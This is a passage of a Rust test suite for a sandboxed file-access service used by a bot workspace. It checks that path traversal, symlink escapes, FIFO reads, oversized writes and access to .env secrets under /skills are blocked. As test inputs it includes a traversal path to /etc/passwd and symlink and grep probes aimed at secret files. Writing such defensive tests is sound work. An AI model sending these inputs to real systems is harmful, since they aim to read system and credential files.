            "/v1/read_bytes",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_empty",
                "path": "/workspace/empty.bin",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(empty.status(), StatusCode::BAD_REQUEST);

    let dir = app
        .clone()
        .oneshot(request_with_json(
            "/v1/read_bytes",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_dir",
                "path": "/workspace/sub",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(dir.status(), StatusCode::BAD_REQUEST);

    let skills = app
        .clone()
        .oneshot(request_with_json(
            "/v1/read_bytes",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_skills",
                "path": "/skills/media-asr/SKILL.md",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(skills.status(), StatusCode::FORBIDDEN);

    let traversal = app
        .oneshot(request_with_json(
            "/v1/read_bytes",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_traversal",
                "path": "/workspace/../etc/passwd",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(traversal.status(), StatusCode::FORBIDDEN);
}

#[cfg(unix)]
#[tokio::test]
async fn read_bytes_rejects_symlink_escape() {
    let state = test_state();
    let ws = test_workspace(&state, "bot:tg:-1");
    fs::create_dir_all(&ws).await.unwrap();
    let outside = tempdir().unwrap();
    let secret = outside.path().join("secret.bin");
    fs::write(&secret, b"top-secret").await.unwrap();
    std::os::unix::fs::symlink(&secret, ws.join("escape.bin")).unwrap();

    let app = app(state);
    let resp = app
        .oneshot(request_with_json(
            "/v1/read_bytes",
            json!({
                "namespace": "bot:tg:-1",
                "run_id": "run_symlink",
                "path": "/workspace/escape.bin",
            }),
        ))
        .await
        .unwrap();
    assert_ne!(resp.status(), StatusCode::OK);
}

#[tokio::test]
async fn skills_dotenv_is_blocked_in_read_grep_and_masked_in_proot_without_creating_workspace() {
    let mut state = test_state();
    let skills = state.skills_root.as_ref().unwrap().clone();
    fs::create_dir_all(skills.join("alpha/nested"))
        .await
        .unwrap();
    fs::write(skills.join("alpha/SKILL.md"), b"# Alpha\nvisible\n")
        .await
        .unwrap();
    fs::write(
        skills.join("alpha/.env"),
        b"SECRET_TOKEN=top-secret-value\n",
    )
    .await
    .unwrap();
    fs::write(
        skills.join("alpha/nested/.env"),
        b"NESTED_SECRET=nested-secret\n",
    )
    .await
    .unwrap();
    let ns_workspace = test_workspace(&state, "skills-only-ns");
    let app = app(state.clone());

    let read_skill = app
        .clone()
        .oneshot(request_with_json(
            "/v1/read",
            json!({
                "namespace": "skills-only-ns",
                "run_id": "run",
                "path": "/skills/alpha/SKILL.md",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(read_skill.status(), StatusCode::OK);
    assert!(!ns_workspace.exists());

    for env_path in ["/skills/alpha/.env", "/skills/alpha/nested/.env"] {
        let read_env = app
            .clone()
            .oneshot(request_with_json(
                "/v1/read",
                json!({
                    "namespace": "skills-only-ns",
                    "run_id": "run",
                    "path": env_path,
                }),
            ))
            .await
            .unwrap();
        assert_eq!(read_env.status(), StatusCode::FORBIDDEN, "{env_path}");

        let grep_env = app
            .clone()
            .oneshot(request_with_json(
                "/v1/grep",
                json!({
                    "namespace": "skills-only-ns",
                    "run_id": "run",
                    "pattern": "SECRET",
                    "path": env_path,
                }),
            ))
            .await
            .unwrap();
        assert_eq!(grep_env.status(), StatusCode::FORBIDDEN, "{env_path}");
    }

    let grep_all = app
        .clone()
        .oneshot(request_with_json(
            "/v1/grep",
            json!({
                "namespace": "skills-only-ns",
                "run_id": "run",
                "pattern": "top-secret-value|nested-secret|visible",
                "path": "/skills",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(grep_all.status(), StatusCode::OK);
    let body: TextResponse =
        serde_json::from_slice(&to_bytes(grep_all.into_body(), usize::MAX).await.unwrap()).unwrap();
    assert!(body.output.contains("/skills/alpha/SKILL.md:2:visible"));
    assert!(!body.output.contains("top-secret-value"));
    assert!(!body.output.contains("nested-secret"));
    assert!(!ns_workspace.exists());

    #[cfg(unix)]
    {
        fs::create_dir_all(skills.join("linked")).await.unwrap();
        std::os::unix::fs::symlink(skills.join("alpha/.env"), skills.join("linked/.env")).unwrap();
        state.bash_sandbox = BashSandboxMode::Proot;
        let common = common("skills-proot-ns", "run");
        let identity = valid_identity(&common);
        let (target, cleanup) = shell_exec_target(
            &state,
            &identity,
            "mask-check",
            "true",
            &test_workspace(&state, &common.namespace),
            "/workspace",
        )
        .await
        .unwrap();
        for expected in [
            "/dev/null:/skills/alpha/.env",
            "/dev/null:/skills/alpha/nested/.env",
            "/dev/null:/skills/linked/.env",
        ] {
            assert!(
                target.args.contains(&expected.to_string()),
                "missing {expected} in {:?}",
                target.args
            );
        }
        fs::remove_dir_all(cleanup.unwrap()).await.unwrap();
    }
}

#[cfg(unix)]
#[tokio::test]
async fn fifo_is_rejected_without_blocking_across_file_endpoints() {
    let state = test_state();
    let ws = test_workspace(&state, "fifo-ns");
    fs::create_dir_all(&ws).await.unwrap();
    let fifo = ws.join("hang.fifo");
    let status = std::process::Command::new("mkfifo")
        .arg(&fifo)
        .status()
        .unwrap();
    assert!(status.success());

    let app = app(state);
    for (endpoint, body) in [
        (
            "/v1/read",
            json!({"namespace": "fifo-ns", "run_id": "r", "path": "/workspace/hang.fifo"}),
        ),
        (
            "/v1/read_bytes",
            json!({"namespace": "fifo-ns", "run_id": "r", "path": "/workspace/hang.fifo"}),
        ),
        (
            "/v1/grep",
            json!({"namespace": "fifo-ns", "run_id": "r", "pattern": "x", "path": "/workspace/hang.fifo"}),
        ),
        (
            "/v1/edit",
            json!({"namespace": "fifo-ns", "run_id": "r", "path": "/workspace/hang.fifo", "patch": "@@ -1 +1 @@\n-a\n+b\n"}),
        ),
    ] {
        let resp = timeout(
            Duration::from_secs(2),
            app.clone().oneshot(request_with_json(endpoint, body)),
        )
        .await
        .unwrap_or_else(|_| panic!("{endpoint} hung on FIFO"))
        .unwrap();
        assert!(
            resp.status().is_client_error(),
            "{endpoint}: {}",
            resp.status()
        );
    }
}

#[tokio::test]
async fn write_bytes_streams_binary_enforces_limits_and_cleans_up_on_error() {
    let state = test_state();
    let ws = test_workspace(&state, "wb-ns");
    let app = app(state);

    let payload: Vec<u8> = (0..(150 * 1024)).map(|i| (i % 251) as u8).collect();
    let expected_sha = hex_string(&Sha256::digest(&payload));
    let chunks = payload
        .chunks(32 * 1024)
        .map(|c| Ok::<_, std::io::Error>(bytes::Bytes::copy_from_slice(c)))
        .collect::<Vec<_>>();
    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/v1/write_bytes")
                .header("content-type", "application/octet-stream")
                .header("x-runtime-namespace", "wb-ns")
                .header("x-runtime-run-id", "run-1")
                .header("x-runtime-path", "/workspace/.tg_media/clip.bin")
                .body(Body::from_stream(futures_util::stream::iter(chunks)))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let parsed: WriteBytesResponse =
        serde_json::from_slice(&to_bytes(resp.into_body(), usize::MAX).await.unwrap()).unwrap();
    assert!(parsed.ok);
    assert_eq!(parsed.path, "/workspace/.tg_media/clip.bin");
    assert_eq!(parsed.bytes_written, payload.len() as u64);
    assert_eq!(parsed.sha256, expected_sha);
    assert_eq!(
        fs::read(ws.join(".tg_media/clip.bin")).await.unwrap(),
        payload
    );

    // 0-byte file allowed
    let empty_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/v1/write_bytes")
                .header("x-runtime-namespace", "wb-ns")
                .header("x-runtime-run-id", "run-empty")
                .header("x-runtime-path", "/workspace/.tg_media/empty.bin")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(empty_resp.status(), StatusCode::OK);
    let empty_parsed: WriteBytesResponse =
        serde_json::from_slice(&to_bytes(empty_resp.into_body(), usize::MAX).await.unwrap())
            .unwrap();
    assert_eq!(empty_parsed.bytes_written, 0);
    assert_eq!(empty_parsed.sha256, hex_string(&Sha256::digest(b"")));

    // Streamed body exceeding x-runtime-max-bytes returns 413 and preserves existing file with no temp leftovers
    let oversized_chunks = vec![
        Ok::<_, std::io::Error>(bytes::Bytes::from_static(b"12345")),
        Ok(bytes::Bytes::from_static(b"67890")),
    ];
    let over = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/v1/write_bytes")
                .header("x-runtime-namespace", "wb-ns")
                .header("x-runtime-run-id", "run-over")
                .header("x-runtime-path", "/workspace/.tg_media/clip.bin")
                .header("x-runtime-max-bytes", "8")
                .body(Body::from_stream(futures_util::stream::iter(
                    oversized_chunks,
                )))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(over.status(), StatusCode::PAYLOAD_TOO_LARGE);
    assert_eq!(
        fs::read(ws.join(".tg_media/clip.bin")).await.unwrap(),
        payload
    );
    let tmp_count = std::fs::read_dir(ws.join(".tg_media"))
        .unwrap()
        .filter_map(Result::ok)
        .filter(|e| e.file_name().to_string_lossy().contains(".tmp"))
        .count();
    assert_eq!(tmp_count, 0);

    // Rejects /skills target
    let skills_reject = app
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/v1/write_bytes")
                .header("x-runtime-namespace", "wb-ns")
                .header("x-runtime-run-id", "run-skills")
                .header("x-runtime-path", "/skills/escape.bin")
                .body(Body::from("nope"))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(skills_reject.status(), StatusCode::FORBIDDEN);
}

#[cfg(unix)]
#[tokio::test]
async fn reset_removes_owner_unreadable_directories_and_missing_paths_are_not_403_or_404() {
    use std::os::unix::fs::PermissionsExt as _;

    let state = test_state();
    let ws = test_workspace(&state, "locked-ns");
    let locked = ws.join("locked/inner");
    fs::create_dir_all(&locked).await.unwrap();
    fs::write(locked.join("file.txt"), b"data").await.unwrap();
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o000)).unwrap();
    std::fs::set_permissions(ws.join("locked"), std::fs::Permissions::from_mode(0o000)).unwrap();

    let app = app(state);

    let missing_read = app
        .clone()
        .oneshot(request_with_json(
            "/v1/read",
            json!({"namespace": "missing-ns", "run_id": "r", "path": "/workspace/nope.txt"}),
        ))
        .await
        .unwrap();
    assert_eq!(missing_read.status(), StatusCode::BAD_REQUEST);

    let missing_bytes = app
        .clone()
        .oneshot(request_with_json(
            "/v1/read_bytes",
            json!({"namespace": "missing-ns", "run_id": "r", "path": "/workspace/nope.txt"}),
        ))
        .await
        .unwrap();
    assert_eq!(missing_bytes.status(), StatusCode::BAD_REQUEST);

    let reset = app
        .oneshot(request_with_json(
            "/v1/reset",
            json!({"namespace": "locked-ns", "run_id": "reset"}),
        ))
        .await
        .unwrap();
    assert_eq!(reset.status(), StatusCode::OK);
    assert!(!ws.exists());
}

#[tokio::test]
async fn grep_handles_deep_directory_tree_without_overflow_or_fd_exhaustion() {
    let state = test_state();
    let ws = test_workspace(&state, "deep-grep");
    let mut cur = ws.clone();
    for i in 0..140 {
        cur = cur.join(format!("d{i}"));
    }
    fs::create_dir_all(&cur).await.unwrap();
    fs::write(ws.join("top.txt"), b"needle\n").await.unwrap();
    fs::write(cur.join("bottom.txt"), b"needle\n")
        .await
        .unwrap();

    let app = app(state);
    let resp = app
        .oneshot(request_with_json(
            "/v1/grep",
            json!({
                "namespace": "deep-grep",
                "run_id": "r",
                "pattern": "needle",
                "path": "/workspace",
            }),
        ))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let parsed: TextResponse =
        serde_json::from_slice(&to_bytes(resp.into_body(), usize::MAX).await.unwrap()).unwrap();
    assert!(parsed.output.contains("/workspace/top.txt:1:needle"));
    assert!(parsed.truncated);
}
